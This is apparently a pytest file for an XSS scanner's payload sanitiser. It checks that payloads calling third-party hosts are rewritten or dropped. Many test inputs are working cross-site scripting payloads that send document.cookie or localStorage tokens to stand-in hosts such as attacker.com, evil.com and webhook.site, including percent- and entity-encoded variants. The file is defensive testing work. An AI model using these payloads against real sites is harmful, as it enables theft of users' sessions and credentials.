"""Payload safety: no third-party callbacks, no live exfiltration."""

from __future__ import annotations

from xoxss.detection.payload import catalog_by_context
from xoxss.scan.payloads import PayloadEngine
from xoxss.scan.safety import (
    SAFE_CALLBACK,
    contains_external_url,
    has_external_callback,
    sanitize_payload,
)
from xoxss.utils.console import Console


def test_callback_host_is_rewritten() -> None:
    payload = "<img src=x onerror=\"fetch('https://attacker.com/?c='+document.cookie)\">"
    cleaned = sanitize_payload(payload)
    assert "attacker.com" not in cleaned
    assert SAFE_CALLBACK in cleaned
    assert not has_external_callback(cleaned)


def test_cookie_read_is_neutered_only_with_network_sink() -> None:
    exfil = "<script>new Image().src='https://attacker.com/?c='+document.cookie</script>"
    cleaned = sanitize_payload(exfil)
    assert "document.cookie" not in cleaned

    proof = "<script>alert(document.cookie)</script>"
    assert "document.cookie" in sanitize_payload(proof)


def test_storage_read_is_neutered_with_network_sink() -> None:
    payload = "<script>fetch('//evil.com/?t='+localStorage.getItem('token'))</script>"
    cleaned = sanitize_payload(payload)
    assert "evil.com" not in cleaned
    assert "localStorage.getItem" not in cleaned


def test_sanitisation_is_idempotent() -> None:
    payload = "<script>fetch('https://attacker.com/?c='+document.cookie)</script>"
    once = sanitize_payload(payload)
    assert sanitize_payload(once) == once


def test_loading_attribute_with_external_host_is_rewritten() -> None:
    cleaned = sanitize_payload("<script src=http://xss.com/xss.js></script>")
    assert "xss.com" not in cleaned
    assert "<script src=" + SAFE_CALLBACK in cleaned


def test_frame_and_form_targets_are_rewritten() -> None:
    for payload in (
        '<iframe src="http://google.com/"></iframe>',
        '<form action="http://collect.example/post">',
    ):
        cleaned = sanitize_payload(payload)
        assert "google.com" not in cleaned
        assert "collect.example" not in cleaned
        assert SAFE_CALLBACK in cleaned


def test_xml_namespaces_are_preserved_verbatim() -> None:
    """Namespaces are not fetches; rewriting them would break every SVG payload."""
    payload = (
        '<svg xmlns="http://www.w3.org/2000/svg">'
        '<a xmlns:xlink="http://www.w3.org/1999/xlink" xlink:href="javascript:alert(1)">x</a></svg>'
    )
    assert sanitize_payload(payload) == payload


def test_local_and_relative_urls_are_untouched() -> None:
    for payload in (
        "<img src=x onerror=alert(1)>",
        "<img src='/static/logo.png'>",
        '<a href="http://example.com/page">link</a>',
    ):
        assert sanitize_payload(payload) == payload


def test_loading_attribute_rewrite_is_idempotent() -> None:
    once = sanitize_payload("<script src=http://xss.com/xss.js></script>")
    assert sanitize_payload(once) == once


def test_bundled_catalog_has_no_external_callbacks() -> None:
    vectors = catalog_by_context("html")
    assert vectors
    for payload in vectors:
        assert not has_external_callback(payload), payload[:120]


def test_any_fqdn_fetch_target_is_rewritten() -> None:
    """Beyond the known-callback list: XHR/fetch/object/link/window.open."""
    cases = (
        "<script>var r=new XMLHttpRequest();r.open('GET','http://html5sec.org/xssme2');r.send();</script>",
        "<script>fetch('https://www.google.com/')</script>",
        '<object data="http://jsfiddle.net/abc/"></object>',
        '<LINK REL="stylesheet" HREF="http://ha.ckers.org/xss.css">',
        "<img src=x onerror=\"window.open('https://www.google.com/')\">",
        '<iframe src="view-source:http://www.example.org/"></iframe>',
        "<script>fetch('//evil-cdn.example.net/x')</script>",
    )
    for payload in cases:
        cleaned = sanitize_payload(payload)
        assert cleaned, payload
        assert SAFE_CALLBACK in cleaned, cleaned
        assert not contains_external_url(cleaned), cleaned


def test_percent_encoded_exfiltration_payload_is_dropped() -> None:
    payload = "<script>fetch('http%3A%2F%2Fevil.com%2Fx')</script>"
    assert sanitize_payload(payload) == ""


def test_entity_encoded_attribute_url_cannot_survive() -> None:
    payload = '<script src="&#104;ttp://evil.com/x.js"></script>'
    cleaned = sanitize_payload(payload)
    assert "evil.com" not in cleaned


def test_concatenated_known_callback_is_dropped() -> None:
    payload = "<script>fetch('http://'+'html5sec.org/x')</script>"
    assert sanitize_payload(payload) == ""


def test_nested_scheme_and_numeric_hosts_are_rewritten() -> None:
    nested = sanitize_payload("<mtext>http://http://google.com</mtext>")
    assert "google.com" not in nested
    numeric = sanitize_payload("<script src=//3334957647/1></script>")
    assert "3334957647" not in numeric
    assert SAFE_CALLBACK in numeric


def test_every_loaded_engine_pool_is_provably_clean() -> None:
    """The property operators rely on: no served payload references a
    third-party FQDN in raw or decoded form (xmlns declarations aside)."""
    engine = PayloadEngine(Console(quiet=True, log_file=None))
    pools = list(engine.lazy_payloads)
    for values in engine.payloads.values():
        pools.extend(values)
    for values in engine.catalog.values():
        pools.extend(values)
    assert pools
    offenders = [p for p in pools if contains_external_url(p)]
    assert not offenders, offenders[:3]


def _engine(tmp_path, **kwargs) -> PayloadEngine:
    kwargs.setdefault("lazy_payloads", False)
    kwargs.setdefault("catalog_payloads", False)
    return PayloadEngine(Console(quiet=True, log_file=None), **kwargs)


def test_engine_loads_txt_file_and_drops_exfiltration(tmp_path) -> None:
    path = tmp_path / "payloads.txt"
    path.write_text(
        "# comment line\n"
        "<svg onload=alert(1)>\n"
        "<script>fetch('http://evil.com/x')</script>\n"
        "html|<b onmouseover=alert(2)>\n"
        "<svg onload=alert(1)>\n",
        encoding="utf-8",
    )
    engine = _engine(tmp_path, extra_file=str(path))
    generic = engine.payloads["generic"]
    assert "<svg onload=alert(1)>" in generic
    assert generic.count("<svg onload=alert(1)>") == 1
    assert "<b onmouseover=alert(2)>" in engine.payloads["html"]
    assert all(not contains_external_url(p) for values in engine.payloads.values() for p in values)


def test_engine_loads_json_file_shapes(tmp_path) -> None:
    path = tmp_path / "payloads.json"
    path.write_text(
        '["<i onfocus=alert(3)>", {"payload": "<u onfocus=alert(4)>", "context": "html"}]',
        encoding="utf-8",
    )
    engine = _engine(tmp_path, extra_file=str(path))
    assert "<i onfocus=alert(3)>" in engine.payloads["generic"]
    assert "<u onfocus=alert(4)>" in engine.payloads["html"]


def test_engine_remote_file_is_sanitized(tmp_path) -> None:
    path = tmp_path / "remote.txt"
    path.write_text(
        "<script>fetch('https://webhook.site/abc')</script>\n<svg onload=alert(5)>\n",
        encoding="utf-8",
    )
    engine = _engine(tmp_path, remote_files=[str(path)])
    assert "<svg onload=alert(5)>" in engine.remote_payloads
    assert all(not contains_external_url(p) for p in engine.remote_payloads)


def test_engine_missing_file_and_register_drop(tmp_path) -> None:
    engine = _engine(tmp_path, extra_file=str(tmp_path / "nope.txt"))
    assert engine._register("generic", "<script>fetch('http://evil.com/x')</script>") is True
    assert engine._register("generic", "<script>fetch('http%3A%2F%2Fevil.com%2Fx')</script>") is False
    assert all(not contains_external_url(p) for p in engine.payloads["generic"])


def test_engine_clone_is_structurally_independent(tmp_path) -> None:
    engine = _engine(tmp_path)
    clone = engine.clone()
    assert clone.payloads is not engine.payloads
    clone.payloads["generic"].append("<svg onload=alert(9)>")
    assert "<svg onload=alert(9)>" not in engine.payloads["generic"]


def test_engine_payloads_for_limit_and_render(tmp_path) -> None:
    engine = _engine(tmp_path)
    limited = engine.payloads_for("html", limit=2)
    assert len(limited) == 2
    rendered = engine.render("<script>{m}</script>", "zxtoken123")
    assert "zxtoken123" in rendered
    assert "{m}" not in rendered
    assert engine.render("x={t}", "zxtoken123") == "x=zxtoken123"
